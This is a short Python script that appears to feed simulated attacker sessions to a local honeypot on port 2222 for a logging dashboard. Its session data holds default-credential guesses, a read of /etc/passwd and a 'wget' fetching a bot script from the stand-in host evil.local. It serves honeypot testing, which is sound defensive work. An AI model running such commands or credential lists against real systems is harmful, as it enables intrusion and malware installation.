import socket
import time

HOST = "127.0.0.1"
PORT = 2222

SESSIONS = [
    ["admin", "wrongpass1", "admin", "12345", "root", "toor", "whoami", "uname -a", "wget http://evil.local/bot.sh", "exit"],
    ["ubuntu", "qwerty", "pi", "raspberry", "ls -la", "cat /etc/passwd", "exit"],
]


def run_session(lines: list[str]) -> None:
    with socket.create_connection((HOST, PORT), timeout=5) as sock:
        time.sleep(0.1)
        for line in lines:
            sock.sendall((line + "\n").encode("utf-8"))
            time.sleep(0.15)


if __name__ == "__main__":
    print(f"[*] Sending simulated probes to {HOST}:{PORT}...")
    for session in SESSIONS:
        run_session(session)
    print("[+] Done! Open dashboard.py and click 'Refresh Logs' to inspect the TTPs.")
